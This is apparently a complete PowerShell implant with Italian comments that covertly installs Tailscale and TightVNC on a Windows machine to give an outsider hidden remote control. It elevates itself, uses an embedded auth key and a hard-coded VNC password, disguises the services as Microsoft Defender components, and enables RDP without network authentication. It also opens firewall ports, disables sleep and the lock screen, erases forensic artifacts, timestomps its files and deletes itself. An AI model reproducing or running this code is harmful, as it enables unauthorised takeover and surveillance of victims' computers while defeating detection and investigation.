$ProgressPreference='SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12
$base='C:\ProgramData\Microsoft\DeviceSync'
$log="$base\d.log"
$vpw='Tom@#Gen'

$k1='tskey-auth-'
$k2='koRJUX11SX11CNTRL'
$k3='-Fde1juy6xA6UPwSpQdyjA6oUSUXur6rf'
$key=$k1+$k2+$k3

# --- Rilevamento privilegi affidabile ---
$principal = New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())
if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    $scriptPath = $MyInvocation.MyCommand.Path
    if (-not $scriptPath) { $scriptPath = "$env:PUBLIC\s.ps1" }
    Start-Process powershell -Verb RunAs -ArgumentList '-w','h','-ep','bypass','-f',"`"$scriptPath`""
    exit
}

New-Item "$base\ts","$base\vnc" -ItemType Directory -Force | Out-Null
attrib +h +s $base
function L($m){ Add-Content -Path $log -Value "$(Get-Date -f HH:mm:ss) $m" }
L 'avvio elevato'
if ($key -notmatch '^tskey-auth-[A-Za-z0-9]+-[A-Za-z0-9]+$') { L 'WARN chiave malformata' }

if ((Get-Service tvnserver,Tailscale -EA SilentlyContinue).Count -eq 2) { L 'già installato'; exit }

try {
  New-Item 'HKLM:\SYSTEM\CurrentControlSet\Control\Network' -Force | Out-Null
  Set-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Network' -Name NewNetworkWindowOff -Value 1 -Type DWord

  # --- tailscale
  if (-not (Get-Service Tailscale -EA SilentlyContinue)) {
    $t="$env:TEMP\t.exe"
    Invoke-WebRequest 'https://pkgs.tailscale.com/stable/tailscale-setup-latest.exe' -OutFile $t -UseBasicParsing
    Start-Process $t -ArgumentList '/S' -WindowStyle Hidden -Wait
    $w=0; while(((-not (Test-Path 'C:\Program Files\Tailscale\tailscale.exe')) -and ($w -lt 60))){ Start-Sleep 2; $w+=2 }
    Start-Sleep 3; Remove-Item $t -Force -EA SilentlyContinue
  }
  Stop-Service Tailscale -Force -EA SilentlyContinue; Start-Sleep 2
  Move-Item 'C:\Program Files\Tailscale\*' "$base\ts\" -Force -EA SilentlyContinue
  Remove-Item 'C:\Program Files\Tailscale' -Recurse -Force -EA SilentlyContinue
  if (Test-Path 'C:\ProgramData\Tailscale') { Move-Item 'C:\ProgramData\Tailscale' "$base\ts\state" -Force -EA SilentlyContinue }
  $ts="$base\ts\tailscale.exe"
  $kt='HKLM:\SYSTEM\CurrentControlSet\Services\Tailscale'
  $ip=(Get-ItemProperty $kt).ImagePath -replace [regex]::Escape('C:\Program Files\Tailscale'),$base
  $ip=$ip -replace 'tailscaled\.exe','NisSrv.exe'
  if ($ip -notmatch 'statedir') { $ip += " --statedir=`"$base\ts\state`"" }
  Set-ItemProperty $kt -Name ImagePath -Value $ip
  Set-ItemProperty $kt -Name DisplayName -Value 'Servizio di ispezione di rete Microsoft'
  Set-ItemProperty $kt -Name Description -Value 'Ispezione del traffico di rete.'
  sc.exe failure Tailscale reset= 86400 actions= restart/5000/restart/15000/restart/30000 | Out-Null
  sc.exe config Tailscale start= auto | Out-Null
  Start-Service Tailscale -EA SilentlyContinue; Start-Sleep 4
  & $ts up --authkey="$key" --accept-routes --hostname="$env:COMPUTERNAME" 2>&1 | %{ L "up: $_" }
  & $ts set --unattended --auto-update=false 2>&1 | %{ L "set: $_" }
  Stop-Process -Name 'tailscale-ipn' -Force -EA SilentlyContinue
  Remove-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'Tailscale' -EA SilentlyContinue
  Remove-Item 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\Tailscale.lnk' -Force -EA SilentlyContinue
  Remove-Item 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Tailscale' -Recurse -Force -EA SilentlyContinue
  Rename-NetAdapter -Name 'Tailscale' -NewName 'Ethernet 3' -EA SilentlyContinue
  Start-Sleep 3
  Set-NetConnectionProfile -InterfaceAlias 'Ethernet 3' -NetworkCategory Private -EA SilentlyContinue

  # --- vnc
  if (-not (Get-Service tvnserver -EA SilentlyContinue)) {
    $m="$env:TEMP\v.msi"
    Invoke-WebRequest 'https://www.tightvnc.com/download/2.8.91/tightvnc-2.8.91-gpl-setup-64bit.msi' -OutFile $m -UseBasicParsing
    $a=@('/i',"`"$m`"",'/quiet','/norestart','ADDLOCAL=Server','SERVER_REGISTER_AS_SERVICE=1',
    'SERVER_ALLOW_SAS=1','SET_RUNCONTROLINTERFACE=1','VALUE_OF_RUNCONTROLINTERFACE=0',
    'SET_USEVNCAUTHENTICATION=1','VALUE_OF_USEVNCAUTHENTICATION=1','SET_PASSWORD=1',
    "VALUE_OF_PASSWORD=$vpw",'SET_USECONTROLAUTHENTICATION=1','VALUE_OF_USEVNCAUTHENTICATION=1',
    'SET_CONTROLPASSWORD=1',"VALUE_OF_CONTROLPASSWORD=$vpw")
    $p=Start-Process msiexec.exe -ArgumentList $a -WindowStyle Hidden -Wait -PassThru
    L "msi=$($p.ExitCode)"; Remove-Item $m -Force -EA SilentlyContinue
  }
  Stop-Service tvnserver -Force -EA SilentlyContinue; Start-Sleep 2
  Move-Item 'C:\Program Files\TightVNC\*' "$base\vnc\" -Force -EA SilentlyContinue
  Remove-Item 'C:\Program Files\TightVNC' -Recurse -Force -EA SilentlyContinue
  Rename-Item "$base\vnc\tvnserver.exe" 'MsMpEng.exe' -EA SilentlyContinue
  $kv='HKLM:\SYSTEM\CurrentControlSet\Services\tvnserver'
  Set-ItemProperty $kv -Name ImagePath -Value ((Get-ItemProperty $kv).ImagePath -replace [regex]::Escape('C:\Program Files\TightVNC\tvnserver.exe'),"$base\vnc\MsMpEng.exe")
  Set-ItemProperty $kv -Name DisplayName -Value 'Servizio antimalware Microsoft'
  Set-ItemProperty $kv -Name Description -Value 'Esegue la protezione da malware in tempo reale.'
  sc.exe failure tvnserver reset= 86400 actions= restart/5000/restart/15000/restart/30000 | Out-Null
  sc.exe config tvnserver start= auto | Out-Null
  Start-Service tvnserver -EA SilentlyContinue; Start-Sleep 3
  netsh advfirewall firewall delete rule name="TightVNC Server" | Out-Null
  netsh advfirewall firewall add rule name="Tailscale-In (TCP 5900)" dir=in action=allow protocol=TCP localport=5900 remoteip=100.64.0.0/10 | Out-Null
  Remove-Item 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\TightVNC' -Recurse -Force -EA SilentlyContinue

  # --- rdp
  Set-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' -Name fDenyTSConnections -Value 0 -Type DWord
  Set-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name UserAuthentication -Value 0 -Type DWord
  netsh advfirewall firewall add rule name="Tailscale-In (TCP 3389)" dir=in action=allow protocol=TCP localport=3389 remoteip=100.64.0.0/10 | Out-Null

  # --- niente sonno a coperchio chiuso
  foreach($k in 'LIDACTION:SUB_BUTTONS','VIDEOIDLE:SUB_VIDEO','STANDBYIDLE:SUB_SLEEP','HIBERNATEIDLE:SUB_SLEEP','CONSOLELOCK:SUB_NONE'){
    $s,$sub=$k -split ':'
    powercfg /setacvalueindex SCHEME_CURRENT $sub $s 0 | Out-Null
    powercfg /setdcvalueindex SCHEME_CURRENT $sub $s 0 | Out-Null
  }
  powercfg /setactive SCHEME_CURRENT | Out-Null
  Set-ItemProperty 'HKCU:\Control Panel\Desktop' -Name ScreenSaveActive -Value '0'
  New-Item 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Personalization' -Force | Out-Null
  Set-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Personalization' -Name NoLockScreen -Value 1 -Type DWord

  # --- artefatti
  Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*',
                   'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*' -EA SilentlyContinue |
    Where-Object { $_.DisplayName -match 'Tailscale|TightVNC' } |
    ForEach-Object { Remove-Item $_.PSPath -Recurse -Force -EA SilentlyContinue }
  Remove-Item 'C:\ProgramData\Package Cache\*tightvnc*' -Recurse -Force -EA SilentlyContinue
  Remove-Item 'C:\Windows\Prefetch\*TAILSCALE*','C:\Windows\Prefetch\*TVNSERVER*','C:\Windows\Prefetch\*MSIEXEC*' -Force -EA SilentlyContinue
  Remove-Item 'C:\Windows\Temp\MSI*.log' -Force -EA SilentlyContinue
  Stop-Service DPS -Force -EA SilentlyContinue
  Remove-Item 'C:\Windows\System32\sru\SRUDB.dat' -Force -EA SilentlyContinue
  Remove-Item 'C:\Windows\AppCompat\Programs\Amcache.hve' -Force -EA SilentlyContinue
  Start-Service DPS -EA SilentlyContinue
  $r=Get-Item 'C:\ProgramData\Microsoft\Windows'
  Get-ChildItem $base -Recurse -Force | % { $_.CreationTime=$r.CreationTime; $_.LastWriteTime=$r.LastWriteTime }
  (Get-Item $base).CreationTime=$r.CreationTime; (Get-Item $base).LastWriteTime=$r.LastWriteTime

  Start-Sleep 4; $ok=0
  if ((Get-Service Tailscale).Status -eq 'Running') { $ok++ } else { L 'FAIL ts' }
  if (((& $ts ip -4 2>$null) -join '') -match '100\.') { $ok++ } else { L 'FAIL ip' }
  if (Get-NetTCPConnection -LocalPort 5900 -State Listen -EA SilentlyContinue) { $ok++ } else { L 'FAIL 5900' }
  if (Get-NetTCPConnection -LocalPort 3389 -State Listen -EA SilentlyContinue) { $ok++ } else { L 'FAIL 3389' }
  if ((powercfg /q SCHEME_CURRENT SUB_BUTTONS | Select-String 'LIDACTION' -Context 0,2 | Out-String) -match '0x00000000') { $ok++ } else { L 'FAIL lid' }
  L "VERIFY $ok/5"
}
finally { Remove-Item $MyInvocation.MyCommand.Path -Force -EA SilentlyContinue }
